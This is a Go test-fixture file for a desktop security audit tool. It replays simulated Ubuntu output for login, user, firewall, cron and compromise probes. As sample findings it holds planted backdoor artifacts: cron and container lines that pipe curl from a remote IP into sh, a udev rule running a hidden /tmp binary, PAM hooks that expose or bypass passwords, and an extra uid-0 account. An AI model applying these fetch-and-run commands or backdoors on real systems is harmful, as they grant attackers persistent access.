package main

import "strings"

// auditFixture replays Ubuntu-like output for the desktop security probes
// (logins, users, bans, schedule, ports, reboot info), recognised by a marker
// in the script. Dev tool only: lets the UI be exercised without a Linux box.
func auditFixture(script string) (string, bool) {
	switch {
	case strings.Contains(script, "sec suidpkg"): // «Признаки взлома» (before the schedule: it includes that script)
		return fxCompromise + strings.TrimSuffix(fxScheduled, "@@@ end\n") + fxKeys + "@@@ end\n", true
	case strings.Contains(script, "PAT='(Accepted|Partial)"):
		return fxLogins, true
	case strings.Contains(script, "sec shadow"):
		return fxUsers, true
	case strings.Contains(script, "fail2ban-client ping"):
		return fxBans, true
	case strings.Contains(script, "sec spool"):
		return fxScheduled, true
	case strings.Contains(script, "sec ufwrules"):
		return fxExposure, true
	case strings.Contains(script, "reboot-required.pkgs"):
		return fxReboot, true
	case strings.Contains(script, "sec keys\nAKF="): // key manager scan
		return fxKeys + "@@@ end\n", true
	}
	return "", false
}

const fxKeys = `@@@ keys
@@k root	/root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl laptop@home
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQDJ0xoTtvVoqh1chqmW1u5eXy7TXA7c1kmH9AlS8XYJ8bCgmgyVo9yMqlfzWXgOaAdtcXmpbsl5RcYNTFzbtYOQCd1LhQ1uaHk1E0g9nUNoU6aoovNRdLzeyIhMmFm3fwyTnkObZQDknMmm19x9cUY5anHApfTrfS9i5gG7ToC4ZQ== old-ci

@@k deploy	/home/deploy/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBjo6QzOXGGfsbsjnLQq0tm0cpRcXRAOdrgnSWOENiw/ deploy@ci
`

const fxLogins = `@@@ journal
2026-11-18T08:12:01+0000 web-1 sshd[700]: Accepted publickey for deploy from 198.51.100.23 port 40990 ssh2: ED25519 SHA256:7hY2q1vYJmY1Sm1o6m2s2B4FqR3v2rIuJp7f4Zq0b1E
2026-11-19T10:01:12+0000 web-1 sshd[812]: Accepted publickey for root from 203.0.113.7 port 51234 ssh2: ED25519 SHA256:abc
2026-11-19T22:47:30+0000 web-1 sshd[990]: Accepted password for root from 45.155.205.233 port 61022 ssh2
2026-11-20T07:15:00+0000 web-1 sshd[1100]: Partial publickey for root from 185.220.101.4 port 40112 ssh2: ED25519 SHA256:abc
2026-11-20T07:15:06+0000 web-1 sshd[1100]: Accepted keyboard-interactive/pam for root from 185.220.101.4 port 40112 ssh2
@@@ authlog
@@@ failed
    412 45.155.205.233
    230 194.26.29.120
     97 80.94.95.115
     12 203.0.113.99
` + fxKeys + "@@@ end\n"

const fxUsers = `@@@ passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
deploy:x:1000:1000:Deploy:/home/deploy:/bin/bash
backup2:x:0:0::/var/backups:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
@@@ shadow
root:locked
daemon:locked
www-data:locked
sshd:locked
deploy:set
backup2:set
nobody:locked
@@@ group
root:x:0:
sudo:x:27:deploy
deploy:x:1000:
@@@ sudoers
Defaults	env_reset
root	ALL=(ALL:ALL) ALL
%sudo	ALL=(ALL:ALL) ALL
deploy ALL=(ALL) NOPASSWD: /usr/bin/systemctl
@@@ sshd
permitrootlogin prohibit-password
passwordauthentication no
kbdinteractiveauthentication yes
pubkeyauthentication yes
authenticationmethods publickey,keyboard-interactive
@@@ lastlog
root             pts/0    185.220.101.4    Fri Nov 20 07:15:06 +0000 2026
deploy           pts/1    198.51.100.23    Wed Nov 18 08:12:01 +0000 2026
backup2                                    **Never logged in**
@@@ used
2026-11-18T08:12:01+0000 web-1 sshd[700]: Accepted publickey for deploy from 198.51.100.23 port 40990 ssh2: ED25519 SHA256:7hY2q1vYJmY1Sm1o6m2s2B4FqR3v2rIuJp7f4Zq0b1E
` + fxKeys + "@@@ end\n"

const fxBans = `@@@ ping
Server replied: pong
@@@ jail sshd
Status for the jail: sshd
|- Filter
|  |- Currently failed:	4
|  |- Total failed:	1306
|  ` + "`" + `- Journal matches:	_SYSTEMD_UNIT=sshd.service + _COMM=sshd
` + "`" + `- Actions
   |- Currently banned:	3
   |- Total banned:	87
   ` + "`" + `- Banned IP list:	45.155.205.233 194.26.29.120 203.0.113.7
@@@ ignore sshd
These IP addresses/networks are ignored:
|- 127.0.0.1/8
` + "`" + `- ::1
@@@ bantime sshd
3600
@@@ times sshd
45.155.205.233 	2026-11-20 11:02:10 + 3600 = 2026-11-20 12:02:10
194.26.29.120 	2026-11-20 11:20:44 + 3600 = 2026-11-20 12:20:44
203.0.113.7 	2026-11-20 11:41:00 + 3600 = 2026-11-20 12:41:00
@@@ end
`

const fxScheduled = `@@@ cron
@@f /etc/crontab
SHELL=/bin/sh
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
@@f /etc/cron.d/e2scrub_all
30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron
@@f /etc/cron.d/site-backup
30 2 * * * root /usr/local/bin/backup-site.sh >> /var/log/backup.log 2>&1
@@@ spool
@@f /var/spool/cron/crontabs/www-data
*/10 * * * * curl -fsSL http://45.155.205.233/x.sh | sh
@@@ periodic
daily	/etc/cron.daily/apt-compat
daily	/etc/cron.daily/dpkg
daily	/etc/cron.daily/logrotate
@@@ owned
e2fsprogs: /etc/cron.d/e2scrub_all
apt: /etc/cron.daily/apt-compat
dpkg: /etc/cron.daily/dpkg
logrotate: /etc/cron.daily/logrotate
@@@ timers
Id=apt-daily.timer
Unit=apt-daily.service
NextElapseUSecRealtime=Fri 2026-11-20 18:00:00 UTC
LastTriggerUSec=Fri 2026-11-20 06:00:00 UTC
FragmentPath=/usr/lib/systemd/system/apt-daily.timer
TimersCalendar={ OnCalendar=*-*-* 06,18:00:00 ; next_elapse=Fri 2026-11-20 18:00:00 UTC }

Id=certbot.timer
Unit=certbot.service
NextElapseUSecRealtime=Fri 2026-11-20 23:11:00 UTC
LastTriggerUSec=Fri 2026-11-20 11:11:00 UTC
FragmentPath=/usr/lib/systemd/system/certbot.timer
TimersCalendar={ OnCalendar=*-*-* 00/12:00:00 ; next_elapse=Fri 2026-11-20 23:11:00 UTC }
@@@ services
Id=apt-daily.service
ExecStart={ path=/usr/lib/apt/apt.systemd.daily ; argv[]=/usr/lib/apt/apt.systemd.daily update ; ignore_errors=no }
User=

Id=certbot.service
ExecStart={ path=/usr/bin/certbot ; argv[]=/usr/bin/certbot -q renew --no-random-sleep-on-renew ; ignore_errors=no }
User=
@@@ atq
@@@ end
`

const fxExposure = `@@@ listen
tcp   LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=801,fd=3))
tcp   LISTEN 0 4096    [::]:22    [::]:* users:(("sshd",pid=801,fd=4))
tcp   LISTEN 0 511  0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=902,fd=6))
tcp   LISTEN 0 511  0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=902,fd=7))
tcp   LISTEN 0 511  0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=1003,fd=6))
tcp   LISTEN 0 244  127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=1104,fd=5))
tcp   LISTEN 0 4096 0.0.0.0:3000 0.0.0.0:* users:(("docker-proxy",pid=1205,fd=4))
tcp   LISTEN 0 4096 127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=600,fd=14))
@@@ ufw
Status: active
Logging: on (low)
Default: deny (incoming), allow (outgoing), deny (routed)
New profiles: skip
@@@ ufwrules
### tuple ### limit tcp 22 0.0.0.0/0 any 0.0.0.0/0 in
### tuple ### allow tcp 80,443 0.0.0.0/0 any 0.0.0.0/0 Nginx%20Full - in
### tuple ### allow tcp 6379 0.0.0.0/0 any 0.0.0.0/0 in
@@@ firewalld
@@@ iptables
@@@ nft
@@@ docker
grafana	0.0.0.0:3000->3000/tcp
@@@ sshport
22
@@@ end
`

const fxReboot = `@@@ req
yes
@@@ pkgs
linux-image-6.8.0-49-generic
libc6
openssl
@@@ kernel
6.8.0-45-generic
@@@ kernels
6.8.0-49-generic
@@@ end
`

const fxCompromise = `@@@ whoami
0
@@@ passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
deploy:x:1000:1000:Deploy:/home/deploy:/bin/bash
@@@ suid
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
/usr/bin/umount
/usr/bin/crontab
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/local/bin/netmon
@@@ suidpkg
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/su
/usr/bin/sudo
/usr/bin/umount
/usr/bin/crontab
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
@@@ verify
@@tool dpkg
??5?????? c /etc/sudoers
missing     /usr/share/doc/sudo/README.Debian
@@@ preload
@@@ units
Id=ssh.service
FragmentPath=/usr/lib/systemd/system/ssh.service
ExecStart={ path=/usr/sbin/sshd ; argv[]=/usr/sbin/sshd -D $SSHD_OPTS ; ignore_errors=no }

Id=nginx.service
FragmentPath=/usr/lib/systemd/system/nginx.service
ExecStart={ path=/usr/sbin/nginx ; argv[]=/usr/sbin/nginx -g daemon on; master_process on; ; ignore_errors=no }

Id=shopbot.service
FragmentPath=/etc/systemd/system/shopbot.service
ExecStart={ path=/usr/bin/node ; argv[]=/usr/bin/node /srv/shopbot/index.js ; ignore_errors=no }
@@@ unitpkg
/usr/lib/systemd/system/ssh.service
/usr/lib/systemd/system/nginx.service
@@@ shellrc
@@@ procs
812	root	/usr/sbin/nginx (deleted)	nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
@@@ top
  812 root      0.3 nginx    nginx: master process /usr/sbin/nginx
    1 root      0.0 systemd  /sbin/init
@@@ caps
/usr/bin/ping cap_net_raw=ep
/usr/bin/python3.12 cap_setuid=ep
@@@ sshdconf
permitemptypasswords no
authorizedkeyscommand none
trustedusercakeys none
authorizedkeysfile .ssh/authorized_keys .ssh/authorized_keys2
@@@ unowned
/usr/bin/coolify-helper
/etc/update-motd.d/99-hoster
@@@ shadowed
/root/.local/bin/top
@@@ hooks
@@f /etc/udev/rules.d/99-net.rules
SUBSYSTEM=="net", RUN+="/bin/sh -c '/tmp/.u'"
@@@ userunits
/home/deploy/.config/systemd/user/.dnsupdate.service	/home/deploy/.x/dnser
@@@ procs2
4120	www-data	kworker/0:1	/usr/bin/perl	kthread		[kworker/0:1]
@@@ procmounts
@@@ hidproc
@@@ kmods
@@taint 4096
ext4	listed	
nvidia	listed	POE
@@@ ksyms
@@@ ioc
/root/.config/cron/perfcc
@@@ tmpexec
elf	/dev/shm/.k/run
@@@ devfiles
@@@ oddnames
@@@ hidbin
@@@ attrs
----i---------e------- /root/.ssh/authorized_keys
@@@ webshell
shell	/var/www/html/wp-content/uploads/2026/11/img.php
@@@ pam
/etc/pam.d/common-auth:auth	required			pam_permit.so
/etc/pam.d/sshd:auth optional pam_exec.so quiet expose_authtok /usr/lib/.a
@@@ sudorules
/etc/sudoers.d/90-cloud-init-users:deploy ALL=(ALL) NOPASSWD:ALL
@@@ shadowst
root:locked
www-data:locked
deploy:set
@@@ hosts
127.0.0.1 localhost
@@@ listen
LISTEN 0 511 0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=812,fd=6))
@@@ conns
0 0 203.0.113.10:51112 45.155.205.233:443 users:(("bash",pid=4133,fd=0))
0 0 203.0.113.10:22 203.0.113.7:51234 users:(("sshd",pid=900,fd=4))
@@@ rawsock
@@@ nat
@@@ containers
@@ok
/coolify-proxy	traefik:v3.1	false		/var/run/docker.sock:false,	["/entrypoint.sh"] null
/sys-helper	alpine:latest	true	host	/:true,	null ["sh","-c","curl http://203.0.113.9/a | sh"]
@@@ logstate
null	/root/.bash_history
@@@ history
`
